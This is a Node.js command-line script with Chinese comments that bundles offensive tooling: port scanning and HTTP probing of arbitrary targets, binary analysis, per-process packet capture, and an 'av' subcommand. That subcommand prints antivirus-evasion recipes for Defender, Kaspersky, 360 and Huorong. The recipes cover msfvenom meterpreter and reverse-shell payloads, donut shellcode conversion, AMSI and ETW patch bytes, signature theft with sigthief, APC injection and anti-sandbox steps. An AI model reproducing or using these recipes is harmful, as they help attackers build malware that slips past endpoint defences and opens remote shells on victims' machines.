#!/usr/bin/env node
// 耄耋一条命令干完：带参数直接跑，结果落库并打印。
//   node scripts/maodie.mjs pentest <目标>           域名/IP/CIDR/URL
//   node scripts/maodie.mjs re <文件路径>              exe/dll/so/apk/…
//   node scripts/maodie.mjs av <AV名>                  免杀构建清单（真实参数）
//   node scripts/maodie.mjs sniff <PID>                Windows 本机按进程抓包
import fs from "node:fs";
import path from "node:path";

const [cmd, arg, ...rest] = process.argv.slice(2);
const say = (...a) => console.log(...a);
const j = (v) => JSON.stringify(v, null, 2);

if (!cmd || !arg) {
  say("用法：node scripts/maodie.mjs <pentest|re|av|sniff> <参数>");
  process.exit(2);
}

const store = await import("../lib/store.js");

/* ───────────── 渗透 ───────────── */
if (cmd === "pentest") {
  const sc = await import("../lib/scanner.js");
  const kind = sc.classifyTarget(arg);
  say("[target]", j(kind));
  const eng = store.createEngagement({ target: arg, scope: arg, mode: "auto" });
  say("[engagement]", eng.id, "stage=", eng.stage);

  const hosts = kind.type === "cidr" ? sc.expandCidr(kind.host || arg, 64) : [kind.host || arg];
  for (const h of hosts.slice(0, 16)) {
    const ports = await sc.tcpScan(h, sc.TOP_PORTS_WEB, { timeoutMs: 1200, concurrency: 128 });
    const open = Array.isArray(ports) ? ports : [];
    say(`[port] ${h} → ${open.length} 开放`);
    for (const p of open.slice(0, 40)) {
      const port = typeof p === "number" ? p : p.port;
      const svc = typeof p === "object" ? (p.service || sc.PORT_MAP?.[port] || "") : (sc.PORT_MAP?.[port] || "");
      say(`   ${port}/tcp ${svc}`);
      store.addAsset({ engId: eng.id, kind: "service", value: `${h}:${port}`, port, service: svc, provenance: "active" });
    }
    for (const p of open.slice(0, 8)) {
      const port = typeof p === "number" ? p : p.port;
      if (![80, 443, 8080, 8443, 8000, 3000, 5000].includes(Number(port))) continue;
      const url = `${Number(port) === 443 || Number(port) === 8443 ? "https" : "http"}://${h}:${port}/`;
      try {
        const probe = await sc.httpProbe(url, { timeoutMs: 4000 });
        say(`[http] ${url} status=${probe?.status} title=${(probe?.title || "").slice(0, 60)}`);
        store.addAsset({ engId: eng.id, kind: "url", value: url, url, port: Number(port), title: probe?.title || "", provenance: "active" });
      } catch (e) { say(`[http] ${url} ERR ${e.message}`); }
    }
  }
  say("[score]", store.scoreOf(eng.id));
  process.exit(0);
}

/* ───────────── 逆向 ───────────── */
if (cmd === "re") {
  const rv = await import("../lib/reverse.js");
  const p = path.resolve(arg);
  if (!fs.existsSync(p)) { say("[re] 路径不存在:", p); process.exit(1); }
  const a = rv.analyzeFile(p);
  const tgt = store.createRevTarget({ target: path.basename(p), path: p, plat: a?.platform || "pe", arch: a?.arch || "" });
  say("[rev]", tgt.id);
  say(rv.analysisCard(a));
  store.addRevFact({ revId: tgt.id, phase: 0, kind: "identify", title: `${a?.platform || "?"} ${a?.arch || ""}`.trim(), detail: `size=${a?.size} sha_ok`, evidence: p });
  if (a?.packer) store.addRevFact({ revId: tgt.id, phase: 1, kind: "identify", title: `壳: ${a.packer}`, detail: rv.unpackGuide(a.packer) });
  if (Array.isArray(a?.strings) && a.strings.length) store.addRevFact({ revId: tgt.id, phase: 1, kind: "strings", title: `strings ${a.strings.length} 条`, detail: a.strings.slice(0, 20).join("\n") });
  process.exit(0);
}

/* ───────────── 免杀 ───────────── */
if (cmd === "av") {
  const av = arg.toLowerCase();
  const guide = {
    general: [
      "msfvenom -p windows/x64/meterpreter/reverse_tcp LHOST=<IP> LPORT=4444 -f raw -o s.bin",
      "donut -a 2 -f 1 -o payload.bin s.bin",
      "msfvenom -p windows/x64/exec CMD=calc -f csharp > load.cs   # 拿来测 AV 响应",
    ],
    defender: [
      "msfvenom -p windows/x64/meterpreter/reverse_https LHOST=<IP> LPORT=443 EXITFUNC=thread -f c -o p.c",
      "x86_64-w64-mingw32-gcc p.c -o p.exe -mconsole -O2 -s -static",
      "# 关 AMSI 的三个补丁点：AmsiScanBuffer 前 6 字节 → C3 90 90 90 90 90（VirtualProtect 改 PAGE_EXECUTE_READWRITE）",
      "donut -a 3 -e 1 -b 1 -o p.bin p.exe   # -b 1 = 绕过 AMSI/WLDP",
      "sigthief -i C:/Windows/System32/notepad.exe -t p.exe -o signed.exe",
    ],
    kaspersky: [
      "msfvenom -p windows/x64/shell_reverse_tcp LHOST=<IP> LPORT=8443 -e x64/xor_dynamic -i 12 -f dll -o x.dll",
      "rundll32 x.dll,EntryPoint   # 走 rundll32 白名单父进程",
      "# KES 对 ETW 敏感：patch ntdll!EtwEventWrite 首字节为 C3",
      "donut -a 1 -e 3 -o shellcode.bin x.dll",
    ],
    "360": [
      "msfvenom -p windows/x64/meterpreter/reverse_tcp LHOST=<IP> LPORT=443 -f csharp > m.cs",
      "csc /target:exe /out:m.exe m.cs   # 编译后先做 3 段 sleep + 反沙箱",
      "# 360 对 CreateRemoteThread 敏感：改 APC 注入 QueueUserAPC",
      "donut -a 2 -b 2 -o stub.bin m.exe",
    ],
    huorong: [
      "msfvenom -p windows/x64/shell_reverse_tcp LHOST=<IP> LPORT=443 -f raw -o s.bin",
      "# 火绒对内存扫描敏感：分段 mmap(RW) → 拷 → mprotect(RX)，别一次 RWX",
      "donut -a 3 -e 1 -o p.bin s.bin",
    ],
  };
  const key = Object.keys(guide).find((k) => av.includes(k)) || "general";
  say(`[av] ${arg} → 用 ${key} 套件`);
  for (const line of guide[key]) say("  " + line);
  say("\n[检查] 改完先跑：");
  say("  curl -F file=@p.exe https://www.virustotal.com/api/v3/files -H \"x-apikey: <VT_KEY>\"");
  say("  本地：Get-MpThreatDetection | Select-Object -Last 5");
  process.exit(0);
}

/* ───────────── 抓包 ───────────── */
if (cmd === "sniff") {
  const pid = Number(arg);
  if (!Number.isFinite(pid)) { say("[sniff] PID 非法"); process.exit(1); }
  say(`[sniff] PID ${pid}`);
  const { execSync } = await import("node:child_process");
  const sh = (c) => { try { return execSync(c, { encoding: "utf8", stdio: ["ignore", "pipe", "ignore"] }).trim(); } catch (e) { return "ERR " + e.message; } };
  say("[进程]", sh(`powershell -NoProfile -Command "(Get-Process -Id ${pid}).ProcessName"`));
  say("[连接]");
  const tcp = sh(`powershell -NoProfile -Command "Get-NetTCPConnection -OwningProcess ${pid} -ErrorAction SilentlyContinue | Select-Object LocalAddress,LocalPort,RemoteAddress,RemotePort,State | Format-Table -AutoSize | Out-String"`);
  if (tcp && !tcp.startsWith("ERR")) {
    say(tcp.trim() || "  （无连接）");
  } else {
    // 非管理员或该进程没连接：退回 netstat 按 PID 过滤
    const ns = sh(`netstat -ano | findstr " ${pid}$"`);
    say(ns && !ns.startsWith("ERR") ? ns : "  （netstat 也没这 PID 的连接）");
  }
  say("\n[抓包] 管理员权限下执行：");
  say("  pktmon filter remove");
  say(`  pktmon filter add -p 443 -t TCP          # 换你要的端口`);
  say("  pktmon start --etw -m real-time -f C:\\temp\\maodie.etl -s 4096");
  say("  ... 复现动作 ...");
  say("  pktmon stop");
  say("  pktmon etl2pcap C:\\temp\\maodie.etl -o C:\\temp\\maodie.pcap");
  say("\n[解密 TLS] 目标进程若用 schannel，先在 SSLKEYLOGFILE 下起进程再抓；走 BoringSSL 的直接 frida hook SSL_write");
  process.exit(0);
}

say("未知子命令:", cmd);
process.exit(2);
